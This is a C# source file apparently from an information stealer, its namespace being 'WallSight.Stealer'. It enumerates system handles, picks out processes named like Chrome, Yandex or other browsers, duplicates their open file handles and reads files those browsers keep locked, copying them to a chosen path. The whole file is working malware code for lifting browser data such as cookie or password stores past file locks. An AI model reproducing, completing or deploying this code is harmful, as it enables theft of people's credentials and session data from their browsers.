using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;

namespace WallSight.Stealer.WinAPI;

public static class HandleHelper
{
    internal static List<SYSTEM_HANDLE_ENTRY> QuerySystemHandles()
    {
        int size = 1 << 20;
        IntPtr buffer = Marshal.AllocHGlobal(size);
        try
        {
            uint status;
            while (
                (
                    status = NativeMethods.NtQuerySystemInformation(
                        NativeMethods.SystemExtendedHandleInformation,
                        buffer,
                        size,
                        out _
                    )
                ) == NativeMethods.STATUS_INFO_LENGTH_MISMATCH
            )
            {
                size *= 2;
                Marshal.FreeHGlobal(buffer);
                buffer = Marshal.AllocHGlobal(size);
            }

            if (status != 0)
                throw new InvalidOperationException(
                    $"NtQuerySystemInformation failed: 0x{status:X}"
                );

            // SYSTEM_HANDLE_INFORMATION_EX:
            //   ULONG_PTR NumberOfHandles;
            //   ULONG_PTR Reserved;
            //   SYSTEM_HANDLE_TABLE_ENTRY_INFO_EX Handles[];
            long count = Marshal.ReadIntPtr(buffer).ToInt64();
            IntPtr entryPtr = IntPtr.Add(buffer, IntPtr.Size * 2);
            int entrySize = Marshal.SizeOf<SYSTEM_HANDLE_ENTRY>();

            var result = new List<SYSTEM_HANDLE_ENTRY>((int)count);
            for (long i = 0; i < count; i++)
            {
                var entry = Marshal.PtrToStructure<SYSTEM_HANDLE_ENTRY>(entryPtr);
                result.Add(entry);
                entryPtr = IntPtr.Add(entryPtr, entrySize);
            }
            return result;
        }
        finally
        {
            Marshal.FreeHGlobal(buffer);
        }
    }

    public static IntPtr? FindFileHandle(string targetPath)
    {
        string normalizedTarget = NormalizePath(targetPath);

        var handles = QuerySystemHandles();

        IntPtr currentProcess = NativeMethods.GetCurrentProcess();

        // Собираем PID браузеров, чтобы не перебирать все 40k+ handles
        var browserPids = new HashSet<uint>();
        foreach (var p in Process.GetProcesses())
        {
            try
            {
                string name = p.ProcessName;
                if (
                    name.Contains("browser", StringComparison.OrdinalIgnoreCase)
                    || name.Contains("yandex", StringComparison.OrdinalIgnoreCase)
                    || name.Contains("chrome", StringComparison.OrdinalIgnoreCase)
                )
                {
                    browserPids.Add((uint)p.Id);
                }
            }
            catch { }
        }

        int opened = 0,
            dupOk = 0,
            disk = 0,
            pathOk = 0;

        foreach (var entry in handles)
        {
            if (entry.UniqueProcessId == IntPtr.Zero)
                continue;

            uint pid = (uint)entry.UniqueProcessId.ToInt64();

            if (browserPids.Count > 0 && !browserPids.Contains(pid))
                continue;

            IntPtr sourceProcess = NativeMethods.OpenProcess(
                NativeMethods.PROCESS_DUP_HANDLE,
                false,
                pid
            );
            if (sourceProcess == IntPtr.Zero)
                continue;
            opened++;

            try
            {
                if (
                    !NativeMethods.DuplicateHandle(
                        sourceProcess,
                        entry.HandleValue,
                        currentProcess,
                        out IntPtr dupHandle,
                        0,
                        false,
                        NativeMethods.DUPLICATE_SAME_ACCESS
                    )
                )
                {
                    continue;
                }
                dupOk++;

                uint fileType = NativeMethods.GetFileType(dupHandle);
                if (fileType != NativeMethods.FILE_TYPE_DISK)
                {
                    NativeMethods.CloseHandle(dupHandle);
                    continue;
                }
                disk++;

                var sb = new StringBuilder(1024);
                uint len = NativeMethods.GetFinalPathNameByHandle(
                    dupHandle,
                    sb,
                    (uint)sb.Capacity,
                    NativeMethods.FILE_NAME_NORMALIZED
                );

                if (len > 0 && len < sb.Capacity)
                {
                    pathOk++;
                    string path = NormalizePath(sb.ToString());

                    if (path.Equals(normalizedTarget, StringComparison.OrdinalIgnoreCase))
                    {
                        return dupHandle;
                    }
                }

                NativeMethods.CloseHandle(dupHandle);
            }
            finally
            {
                NativeMethods.CloseHandle(sourceProcess);
            }
        }
        return null;
    }

    private static string NormalizePath(string path)
    {
        if (path.StartsWith(@"\\?\"))
            path = path.Substring(4);
        if (path.StartsWith(@"\??\"))
            path = path.Substring(4);
        return path.Replace('/', '\\').TrimEnd('\\').ToLowerInvariant();
    }

    public static byte[]? ReadFileContent(IntPtr handle)
    {
        if (!NativeMethods.GetFileSizeEx(handle, out long size) || size <= 0)
            return null;

        IntPtr mapping = NativeMethods.CreateFileMapping(
            handle,
            IntPtr.Zero,
            NativeMethods.PAGE_READONLY,
            0,
            0,
            null
        );

        if (mapping != IntPtr.Zero)
        {
            try
            {
                IntPtr view = NativeMethods.MapViewOfFile(
                    mapping,
                    NativeMethods.FILE_MAP_READ,
                    0,
                    0,
                    UIntPtr.Zero
                );

                if (view != IntPtr.Zero)
                {
                    try
                    {
                        byte[] data = new byte[size];
                        Marshal.Copy(view, data, 0, (int)size);
                        return data;
                    }
                    finally
                    {
                        NativeMethods.UnmapViewOfFile(view);
                    }
                }
            }
            finally
            {
                NativeMethods.CloseHandle(mapping);
            }
        }

        if (!NativeMethods.SetFilePointerEx(handle, 0, out _, NativeMethods.FILE_BEGIN))
            return null;

        byte[] buffer = new byte[size];
        if (!NativeMethods.ReadFile(handle, buffer, (uint)size, out uint read, IntPtr.Zero))
            return null;

        if (read != size)
            Array.Resize(ref buffer, (int)read);
        return buffer;
    }

    public static bool CopyLockedFile(string src, string dst)
    {
        IntPtr? handle = FindFileHandle(src);
        if (handle == null || handle == IntPtr.Zero)
            return false;

        try
        {
            byte[]? data = ReadFileContent(handle.Value);
            if (data == null)
                return false;

            File.WriteAllBytes(dst, data);
            return true;
        }
        finally
        {
            NativeMethods.CloseHandle(handle.Value);
        }
    }
}
